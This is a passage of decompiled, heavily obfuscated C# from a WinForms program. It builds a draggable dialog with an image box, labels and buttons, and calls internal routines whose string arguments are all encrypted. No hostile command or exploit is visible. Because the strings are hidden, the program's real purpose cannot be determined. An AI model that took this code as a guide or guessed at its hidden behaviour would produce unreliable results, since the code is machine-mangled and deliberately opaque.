														label9.Text = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(1672585817) + ((text3.Length > 0) ? (_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1336259240) + text3) : "");
														num9 = -652114139;
														continue;
													}
													break;
												}
											}
										}
										break;
										IL_18f0:
										eC._zd.Click += eC._jg;
										num7 = (int)((num2 * 418480085) ^ 0x69C3844);
									}
								}
							}
							break;
						}
					}
				}
				}
				break;
			}
		}
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static void _vH(IWin32Window P_0, string P_1)
	{
		_hA CS_0024_003C_003E8__locals93 = new _hA();
		Label label5 = default;
		Panel panel = default;
		int num7 = default;
		int num5 = default;
		Label label6 = default;
		int width2 = default;
		Font font2 = default;
		Font font = default;
		Label label = default;
		Label label3 = default;
		int width = default;
		Label label4 = default;
		Label label2 = default;
		while (true)
		{
			int num = 1853146621;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ 0x27978132)) % 26)
				{
				case 22u:
					break;
				case 19u:
					CS_0024_003C_003E8__locals93._VA = new Panel();
					num = ((int)num2 * -818192722) ^ 0x306D68DF;
					continue;
				case 3u:
					CS_0024_003C_003E8__locals93._gH.Controls.Add(label5);
					num = (int)((num2 * 835104615) ^ 0x52BACE92);
					continue;
				case 17u:
					CS_0024_003C_003E8__locals93._VA.Paint += [MethodImpl(MethodImplOptions.NoInlining)] (object obj2, PaintEventArgs e) =>
					{
						e.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
						GraphicsPath graphicsPath = default;
						Pen pen = default;
						while (true)
						{
							int num8 = -754247083;
							while (true)
							{
								uint num9;
								switch ((num9 = (uint)(num8 ^ -1718702578)) % 5)
								{
								case 0u:
									break;
								case 3u:
									graphicsPath = _Nd(new Rectangle(0, 0, CS_0024_003C_003E8__locals93._VA.Width - 1, CS_0024_003C_003E8__locals93._VA.Height - 1), 12);
									pen = new Pen(ColorTranslator.FromHtml(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(204822741)), 1f);
									num8 = -779535260;
									continue;
								case 2u:
									pen.Dispose();
									num8 = ((int)num9 * -1766122935) ^ -1047312967;
									continue;
								case 1u:
									e.Graphics.DrawPath(pen, graphicsPath);
									num8 = (int)((num9 * 2097536624) ^ 0x35009FAC);
									continue;
								default:
									graphicsPath.Dispose();
									return;
								}
								break;
							}
						}
					};
					CS_0024_003C_003E8__locals93._gH.Controls.Add(CS_0024_003C_003E8__locals93._VA);
					CS_0024_003C_003E8__locals93._Nm = new PictureBox();
					num = (int)((num2 * 1330236638) ^ 0x1AF2141A);
					continue;
				case 15u:
					CS_0024_003C_003E8__locals93._VA.Region = new Region(_Nd(new Rectangle(0, 0, 200, 200), 12));
					num = ((int)num2 * -1448620974) ^ 0x3A065323;
					continue;
				case 0u:
					CS_0024_003C_003E8__locals93._Nm.Location = new Point(10, 10);
					num = ((int)num2 * -1667807193) ^ -1546226846;
					continue;
				case 4u:
					CS_0024_003C_003E8__locals93._gH.ShowInTaskbar = false;
					num = (int)((num2 * 193030826) ^ 0x1326EE9B);
					continue;
				case 14u:
					panel.Size = new Size(num7, 5);
					panel.BackColor = _3c;
					num = (int)(num2 * 2045290521) ^ -1745295515;
					continue;
				case 16u:
					CS_0024_003C_003E8__locals93._Nm.Size = new Size(180, 180);
					CS_0024_003C_003E8__locals93._Nm.BackColor = Color.White;
					num = ((int)num2 * -419121187) ^ -755673781;
					continue;
				case 2u:
					CS_0024_003C_003E8__locals93._VA.Size = new Size(200, 200);
					CS_0024_003C_003E8__locals93._VA.BackColor = _Ve;
					num = ((int)num2 * -1366358539) ^ 0x352406AD;
					continue;
				case 5u:
					CS_0024_003C_003E8__locals93._VA.Location = new Point(num5, 80);
					num = ((int)num2 * -1429437306) ^ -1925860772;
					continue;
				case 7u:
					label6.ForeColor = _7d;
					label6.BackColor = Color.Transparent;
					num = (int)((num2 * 1489955777) ^ 0x6259D137);
					continue;
				case 1u:
					new Font(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-1586572433), 13f, FontStyle.Bold);
					num = 1300288743;
					continue;
				case 25u:
					CS_0024_003C_003E8__locals93._gH.Controls.Add(panel);
					label6 = new Label();
					num = (int)((num2 * 33485977) ^ 0xED8F3DB);
					continue;
				case 20u:
					label6.Text = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1101923632);
					num = 141533862;
					continue;
				case 24u:
					label6.Size = new Size(width2, 28);
					CS_0024_003C_003E8__locals93._gH.Controls.Add(label6);
					num = (int)((num2 * 187659880) ^ 0x55D92AAA);
					continue;
				case 12u:
					width2 = num7 - num5 * 2;
					font2 = new Font(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-226888411), 14f, FontStyle.Bold);
					font = new Font(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1309552890), 9.5f);
					num = 1908262565;
					continue;
				case 6u:
					label6.Font = font2;
					num = ((int)num2 * -121382904) ^ 0x3C28AD29;
					continue;
				case 8u:
					CS_0024_003C_003E8__locals93._gH.FormBorderStyle = FormBorderStyle.None;
					CS_0024_003C_003E8__locals93._gH.StartPosition = FormStartPosition.CenterParent;
					num = ((int)num2 * -2024464448) ^ -805721766;
					continue;
				case 13u:
					CS_0024_003C_003E8__locals93._Vj = P_1;
					num = ((int)num2 * -1320435697) ^ 0x618FF082;
					continue;
				case 21u:
					CS_0024_003C_003E8__locals93._gH.BackColor = ColorTranslator.FromHtml(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-2140402742));
					CS_0024_003C_003E8__locals93._gH.Font = font;
					CS_0024_003C_003E8__locals93._gH.Text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1269385876);
					CS_0024_003C_003E8__locals93._gH.Width = num7;
					CS_0024_003C_003E8__locals93._gH.KeyPreview = true;
					panel = new Panel();
					panel.Location = new Point(0, 0);
					num = 2089479960;
					continue;
				case 11u:
					num7 = 460;
					num5 = 26;
					num = (int)((num2 * 1414237047) ^ 0x3EA65009);
					continue;
				case 10u:
					label5 = new Label();
					label5.Text = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1384386803);
					label5.Font = font;
					label5.ForeColor = _FC;
					label5.BackColor = Color.Transparent;
					label5.Location = new Point(num5, 50);
					label5.Size = new Size(width2, 18);
					num = 121270293;
					continue;
				case 18u:
					label6.Location = new Point(num5, 18);
					num = ((int)num2 * -2078252165) ^ 0x1C680028;
					continue;
				case 9u:
					CS_0024_003C_003E8__locals93._gH = new Form();
					num = (int)(num2 * 115740779) ^ -2073854369;
					continue;
				default:
				{
					CS_0024_003C_003E8__locals93._Nm.SizeMode = PictureBoxSizeMode.Zoom;
					CS_0024_003C_003E8__locals93._VA.Controls.Add(CS_0024_003C_003E8__locals93._Nm);
					try
					{
						byte[] array = _dj._nk();
						if (array != null)
						{
							MemoryStream memoryStream = new MemoryStream(array);
							try
							{
								CS_0024_003C_003E8__locals93._Nm.Image = Image.FromStream(memoryStream);
							}
							finally
							{
								if (memoryStream != null)
								{
									while (true)
									{
										IL_0572:
										int num3 = 529106251;
										while (true)
										{
											switch ((num2 = (uint)(num3 ^ 0x27978132)) % 3)
											{
											case 2u:
												break;
											default:
												goto end_IL_0577;
											case 1u:
												goto IL_0595;
											case 0u:
												goto end_IL_0577;
											}
											goto IL_0572;
											IL_0595:
											((IDisposable)memoryStream).Dispose();
											num3 = ((int)num2 * -1400833879) ^ -623316440;
											continue;
											end_IL_0577:
											break;
										}
										break;
									}
								}
							}
						}
					}
					catch
					{
					}
					_dj._Cl((byte[] array2) =>
					{
						byte[] _Pb;
						_hA _yj = default;
						while (true)
						{
							int num8 = -1838378261;
							while (true)
							{
								uint num9;
								switch ((num9 = (uint)(num8 ^ -1452511638)) % 3)
								{
								case 0u:
									break;
								case 2u:
									goto IL_002a;
								default:
									_Pb = array2;
									try
									{
										CS_0024_003C_003E8__locals93._gH.BeginInvoke((Action)(() =>
										{
											try
											{
												if (!_yj._gH.IsDisposed)
												{
													while (true)
													{
														int num10 = 1284537851;
														while (true)
														{
															uint num11;
															switch ((num11 = (uint)(num10 ^ 0x6D07ACE4)) % 3)
															{
															case 0u:
																break;
															case 1u:
																if (_Pb != null)
																{
																	goto IL_003f;
																}
																return;
															default:
															{
																MemoryStream memoryStream2 = new MemoryStream(_Pb);
																try
																{
																	_yj._Nm.Image = Image.FromStream(memoryStream2);
																	return;
																}
																finally
																{
																	if (memoryStream2 != null)
																	{
																		while (true)
																		{
																			IL_0075:
																			int num12 = 1060863380;
																			while (true)
																			{
																				switch ((num11 = (uint)(num12 ^ 0x6D07ACE4)) % 3)
																				{
																				case 2u:
																					break;
																				default:
																					goto end_IL_007a;
																				case 1u:
																					goto IL_0097;
																				case 0u:
																					goto end_IL_007a;
																				}
																				goto IL_0075;
																				IL_0097:
																				((IDisposable)memoryStream2).Dispose();
																				num12 = ((int)num11 * -1200813616) ^ -2022779169;
																				continue;
																				end_IL_007a:
																				break;
																			}
																			break;
																		}
																	}
																}
															}
															}
															break;
															IL_003f:
															num10 = (int)(num11 * 1974929260) ^ -104347865;
														}
													}
												}
											}
											catch
											{
											}
										}));
										return;
									}
									catch
									{
										return;
									}
								}
								break;
								IL_002a:
								_yj = CS_0024_003C_003E8__locals93;
								num8 = ((int)num9 * -14184185) ^ -528738355;
							}
						}
					});
					int num4 = num5 + 200 + 18;
					while (true)
					{
						int num6 = 660261011;
						while (true)
						{
							switch ((num2 = (uint)(num6 ^ 0x27978132)) % 32)
							{
							case 31u:
								break;
							default:
								return;
							case 14u:
								label.BackColor = Color.Transparent;
								num6 = (int)(num2 * 43954277) ^ -1168655816;
								continue;
							case 13u:
								CS_0024_003C_003E8__locals93._gH.Controls.Add(CS_0024_003C_003E8__locals93._Zh);
								num6 = (int)((num2 * 2112679161) ^ 0x11F30429);
								continue;
							case 8u:
								CS_0024_003C_003E8__locals93._if = 0;
								num6 = (int)((num2 * 673440739) ^ 0x6C1CDA2F);
								continue;
							case 5u:
								CS_0024_003C_003E8__locals93._gH.MouseDown += (object obj2, MouseEventArgs e) =>
								{
									CS_0024_003C_003E8__locals93._Vc = true;
									while (true)
									{
										int num8 = 1206988378;
										while (true)
										{
											uint num9;
											switch ((num9 = (uint)(num8 ^ 0x4505D3E0)) % 3)
											{
											case 0u:
												break;
											case 1u:
												goto IL_0029;
											default:
												CS_0024_003C_003E8__locals93._if = e.Y;
												return;
											}
											break;
											IL_0029:
											CS_0024_003C_003E8__locals93._wH = e.X;
											num8 = (int)(num9 * 1248202647) ^ -2011975834;
										}
									}
								};
								num6 = (int)((num2 * 161936746) ^ 0x38D639B4);
								continue;
							case 26u:
								label3.ForeColor = _7d;
								num6 = (int)(num2 * 2056257173) ^ -1930970382;
								continue;
							case 28u:
								CS_0024_003C_003E8__locals93._ZE.Click += [MethodImpl(MethodImplOptions.NoInlining)] (object obj2, EventArgs e) =>
								{
									if (_LB(_dj._IF))
									{
										goto IL_000c;
									}
									goto IL_005b;
									IL_000c:
									int num8 = -121753502;
									goto IL_0011;
									IL_0011:
									while (true)
									{
										uint num9;
										switch ((num9 = (uint)(num8 ^ -1703028863)) % 6)
										{
										case 5u:
											break;
										default:
											return;
										case 1u:
											CS_0024_003C_003E8__locals93._ZE.Text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-966828116);
											num8 = -109192080;
											continue;
										case 2u:
											goto IL_005b;
										case 0u:
											CS_0024_003C_003E8__locals93._ZE.ForeColor = _Di;
											num8 = ((int)num9 * -681605237) ^ 0x33DCC503;
											continue;
										case 3u:
											CS_0024_003C_003E8__locals93._ZE.ForeColor = _4H;
											return;
										case 4u:
											return;
										}
										break;
									}
									goto IL_000c;
									IL_005b:
									CS_0024_003C_003E8__locals93._ZE.Text = _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-17932644);
									num8 = -1854743443;
									goto IL_0011;
								};
								num6 = (int)((num2 * 137552140) ^ 0x59DE7BD3);
								continue;
							case 3u:
								label3.Size = new Size(width, 28);
								num6 = ((int)num2 * -86045276) ^ -372301562;
								continue;
							case 7u:
								label4.Font = font;
								num6 = (int)(num2 * 558382963) ^ -726203679;
								continue;
							case 6u:
								label.Size = new Size(width, 18);
								CS_0024_003C_003E8__locals93._gH.Controls.Add(label);
								num6 = (int)(num2 * 1538058155) ^ -1819726229;
								continue;
							case 9u:
								panel.MouseMove += (object obj2, MouseEventArgs e) =>
								{
									if (CS_0024_003C_003E8__locals93._Vc)
									{
										while (true)
										{
											int num8 = -913395822;
											while (true)
											{
												uint num9;
												switch ((num9 = (uint)(num8 ^ -1965166928)) % 4)
												{
												case 0u:
													break;
												default:
													return;
												case 2u:
													CS_0024_003C_003E8__locals93._gH.Left += e.X - CS_0024_003C_003E8__locals93._wH;
													CS_0024_003C_003E8__locals93._gH.Top += e.Y - CS_0024_003C_003E8__locals93._if;
													CS_0024_003C_003E8__locals93._wH = e.X;
													num8 = (int)((num9 * 864436966) ^ 0x3C656FC3);
													continue;
												case 3u:
													CS_0024_003C_003E8__locals93._if = e.Y;
													num8 = (int)((num9 * 1040456511) ^ 0x111BBBA8);
													continue;
												case 1u:
													return;
												}
												break;
											}
										}
									}
								};
								panel.MouseUp += delegate
								{
									CS_0024_003C_003E8__locals93._Vc = false;
								};
								num6 = ((int)num2 * -101112804) ^ -728127612;
								continue;
							case 23u:
								label.Font = font;
								num6 = ((int)num2 * -780707629) ^ 0x7576A027;
								continue;
							case 17u:
								label4 = new Label();
								label4.Text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(708341596);
								num6 = 261432213;
								continue;
							case 29u:
								label2.Location = new Point(num4, 200);
								label2.Size = new Size(width, 20);
								num6 = (int)(num2 * 87143255) ^ -252784862;
								continue;
							case 24u:
								CS_0024_003C_003E8__locals93._gH.Controls.Add(label3);
								CS_0024_003C_003E8__locals93._ZE = _1f(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(760890043), num4, 134, 120, 34, 2);
								CS_0024_003C_003E8__locals93._gH.Controls.Add(CS_0024_003C_003E8__locals93._ZE);
								num6 = 1894325454;
								continue;
							case 15u:
								CS_0024_003C_003E8__locals93._gH.Controls.Add(label4);
								label2 = new Label();
								label2.Text = ((CS_0024_003C_003E8__locals93._Vj == null) ? "" : CS_0024_003C_003E8__locals93._Vj);
								num6 = 1041556513;
								continue;
							case 2u:
								label3.BackColor = Color.Transparent;
								num6 = (int)(num2 * 706001308) ^ -1258170664;
								continue;
							case 19u:
								label2.Font = new Font(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1212534310), 10f, FontStyle.Bold);
								label2.ForeColor = _7d;
								label2.BackColor = Color.Transparent;
								num6 = 399530063;
								continue;
							case 27u:
								label3 = new Label();
								label3.Text = _dj._IF;
								label3.Font = new Font(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-300841344), 15f, FontStyle.Bold);
								num6 = 1287553480;
								continue;
							case 1u:
								width = num7 - num5 - num4;
								num6 = ((int)num2 * -1357616346) ^ -1486100848;
								continue;
							case 25u:
								CS_0024_003C_003E8__locals93._gH.MouseUp += delegate
								{
									CS_0024_003C_003E8__locals93._Vc = false;
								};
								panel.MouseDown += (object obj2, MouseEventArgs e) =>
								{
									CS_0024_003C_003E8__locals93._Vc = true;
									while (true)
									{
										int num8 = 24054836;
										while (true)
										{
											uint num9;
											switch ((num9 = (uint)(num8 ^ 0x2037F4A1)) % 3)
											{
											case 0u:
												break;
											default:
												return;
											case 2u:
												goto IL_0029;
											case 1u:
												return;
											}
											break;
											IL_0029:
											CS_0024_003C_003E8__locals93._wH = e.X;
											CS_0024_003C_003E8__locals93._if = e.Y;
											num8 = (int)(num9 * 898277815) ^ -497250633;
										}
									}
								};
								num6 = (int)(num2 * 818579912) ^ -861594477;
								continue;
							case 16u:
								CS_0024_003C_003E8__locals93._gH.Height = 362;
								CS_0024_003C_003E8__locals93._gH.Region = new Region(_Nd(new Rectangle(0, 0, CS_0024_003C_003E8__locals93._gH.Width, CS_0024_003C_003E8__locals93._gH.Height), 12));
								CS_0024_003C_003E8__locals93._gH.KeyDown += (object obj2, KeyEventArgs e) =>
								{
									if (e.KeyCode == Keys.Escape)
									{
										while (true)
										{
											int num8 = 847905188;
											while (true)
											{
												uint num9;
												switch ((num9 = (uint)(num8 ^ 0x36DF1836)) % 3)
												{
												case 0u:
													break;
												default:
													return;
												case 2u:
													goto IL_002c;
												case 1u:
													return;
												}
												break;
												IL_002c:
												CS_0024_003C_003E8__locals93._gH.Close();
												num8 = (int)(num9 * 588978840) ^ -96026415;
											}
										}
									}
								};
								CS_0024_003C_003E8__locals93._Vc = false;
								CS_0024_003C_003E8__locals93._wH = 0;
								num6 = ((int)num2 * -86027517) ^ -215767158;
								continue;
							case 0u:
								label.ForeColor = _FC;
								num6 = ((int)num2 * -969111821) ^ -953493412;
								continue;
							case 22u:
								label4.ForeColor = _FC;
								label4.BackColor = Color.Transparent;
								label4.Location = new Point(num4, 182);
								label4.Size = new Size(width, 18);
								num6 = (int)((num2 * 1728988111) ^ 0x14471A37);
								continue;
							case 18u:
								label3.Location = new Point(num4, 102);
								num6 = (int)(num2 * 2011164010) ^ -843939195;
								continue;
							case 30u:
							{
								CS_0024_003C_003E8__locals93._Zh.Click += [MethodImpl(MethodImplOptions.NoInlining)] (object obj2, EventArgs e) =>
								{
									if (_LB(CS_0024_003C_003E8__locals93._Vj))
									{
										goto IL_000d;
									}
									goto IL_0037;
									IL_000d:
									int num8 = 1083090345;
									goto IL_0012;
									IL_0012:
									while (true)
									{
										uint num9;
										switch ((num9 = (uint)(num8 ^ 0x39845D18)) % 5)
										{
										case 3u:
											break;
										case 4u:
											goto IL_0037;
										case 0u:
											CS_0024_003C_003E8__locals93._Zh.ForeColor = _4H;
											return;
										case 1u:
											CS_0024_003C_003E8__locals93._Zh.Text = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-188530792);
											num8 = 1330002952;
											continue;
										default:
											CS_0024_003C_003E8__locals93._Zh.ForeColor = _Di;
											return;
										}
										break;
									}
									goto IL_000d;
									IL_0037:
									CS_0024_003C_003E8__locals93._Zh.Text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(529643040);
									num8 = 1735299753;
									goto IL_0012;
								};
								Button button = _1f(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-497069415), num7 - num5 - 120, 300, 120, 40, 0);
								CS_0024_003C_003E8__locals93._gH.Controls.Add(button);
								button.Click += delegate
								{
									CS_0024_003C_003E8__locals93._gH.Close();
								};
								num6 = 2141241090;
								continue;
							}
							case 4u:
								label = new Label();
								label.Text = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(1581688691);
								num6 = 53709573;
								continue;
							case 10u:
								CS_0024_003C_003E8__locals93._gH.ShowDialog(P_0);
								num6 = (int)(num2 * 316925922) ^ -1327773805;
								continue;
							case 11u:
								CS_0024_003C_003E8__locals93._gH.Controls.Add(label2);
								CS_0024_003C_003E8__locals93._Zh = _1f(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1366737988), num4, 224, 120, 34, 2);
								num6 = 1411747967;
								continue;
							case 12u:
								label.Location = new Point(num4, 84);
								num6 = (int)(num2 * 2052734679) ^ -1727727008;
								continue;
							case 20u:
								CS_0024_003C_003E8__locals93._gH.MouseMove += (object obj2, MouseEventArgs e) =>
								{
									if (CS_0024_003C_003E8__locals93._Vc)
									{
										while (true)
										{
											int num8 = 635457521;
											while (true)
											{
												uint num9;
												switch ((num9 = (uint)(num8 ^ 0x629B0613)) % 6)
												{
												case 0u:
													break;
												default:
													return;
												case 5u:
													CS_0024_003C_003E8__locals93._wH = e.X;
													num8 = (int)(num9 * 2126563479) ^ -1509871673;
													continue;
												case 2u:
													CS_0024_003C_003E8__locals93._gH.Top += e.Y - CS_0024_003C_003E8__locals93._if;
													num8 = (int)((num9 * 2131091953) ^ 0x7A6B3476);
													continue;
												case 4u:
													CS_0024_003C_003E8__locals93._gH.Left += e.X - CS_0024_003C_003E8__locals93._wH;
													num8 = (int)(num9 * 228477824) ^ -1753825151;
													continue;
												case 3u:
													CS_0024_003C_003E8__locals93._if = e.Y;
													num8 = ((int)num9 * -2131997719) ^ 0x3EE64353;
													continue;
												case 1u:
													return;
												}
												break;
											}
										}
									}
								};
								num6 = (int)(num2 * 1876995253) ^ -2112107505;
								continue;
							case 21u:
								return;
							}
							break;
						}
					}
				}
				}
				break;
			}
		}
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	private static void _2b()
	{
		try
		{
			if (_pl._1E)
			{
				goto IL_000a;
			}
			goto IL_00c8;
			IL_000a:
			int num = 971783504;
			goto IL_000f;
			IL_000f:
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ 0x7C289F6F)) % 7)
				{
				case 0u:
					break;
				default:
					return;
				case 6u:
				{
					int num3;
					int num4;
					if (_pl._hI())
					{
						num3 = 1974608942;
						num4 = num3;
					}
					else
					{
						num3 = 296629286;
						num4 = num3;
					}
					num = num3 ^ (int)(num2 * 1591018991);
					continue;
				}
				case 4u:
					_dK(null, 1, _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-2039906346), _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1081301493), "", _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1345052898), "");
					num = 36913844;
					continue;
				case 3u:
					return;
				case 1u:
					return;
				case 5u:
					goto IL_00c8;
				case 2u:
					return;
				}
				break;
			}
			goto IL_000a;
			IL_00c8:
			_pl._1E = true;
			num = 533151785;
			goto IL_000f;
		}
		catch
		{
		}
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	internal static void _Ui(string P_0)
	{
		try
		{
			_dK(null, 2, _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-137555254), _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-236948303), _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-148157283) + P_0, _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-699175655), "");
		}
		catch
		{
		}
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static bool _S()
	{
		if (!_PC._8B())
		{
			while (true)
			{
				int num = 409307898;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x737AE612)) % 3)
					{
					case 2u:
						break;
					case 1u:
						goto IL_002a;
					default:
						return false;
					}
					break;
					IL_002a:
					_dK(null, 2, _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1945646028), _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(136335540), "", _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(749269606), "");
					num = 608910452;
				}
			}
		}
		try
		{
			_pl._Qj();
		}
		catch
		{
		}
		try
		{
			_pl._Nc();
		}
		catch
		{
		}
		if (_dj._Lk)
		{
			int kM = default;
			while (true)
			{
				int num3 = 1042571119;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num3 ^ 0x737AE612)) % 10)
					{
					case 6u:
						break;
					case 2u:
						goto IL_00cd;
					case 3u:
						goto IL_00e4;
					case 4u:
						goto IL_00fb;
					case 0u:
						goto IL_0115;
					case 1u:
						goto IL_0132;
					case 9u:
						goto IL_0152;
					case 8u:
						goto IL_0169;
					case 7u:
						goto IL_0180;
					default:
						goto IL_0197;
					}
					break;
					IL_0197:
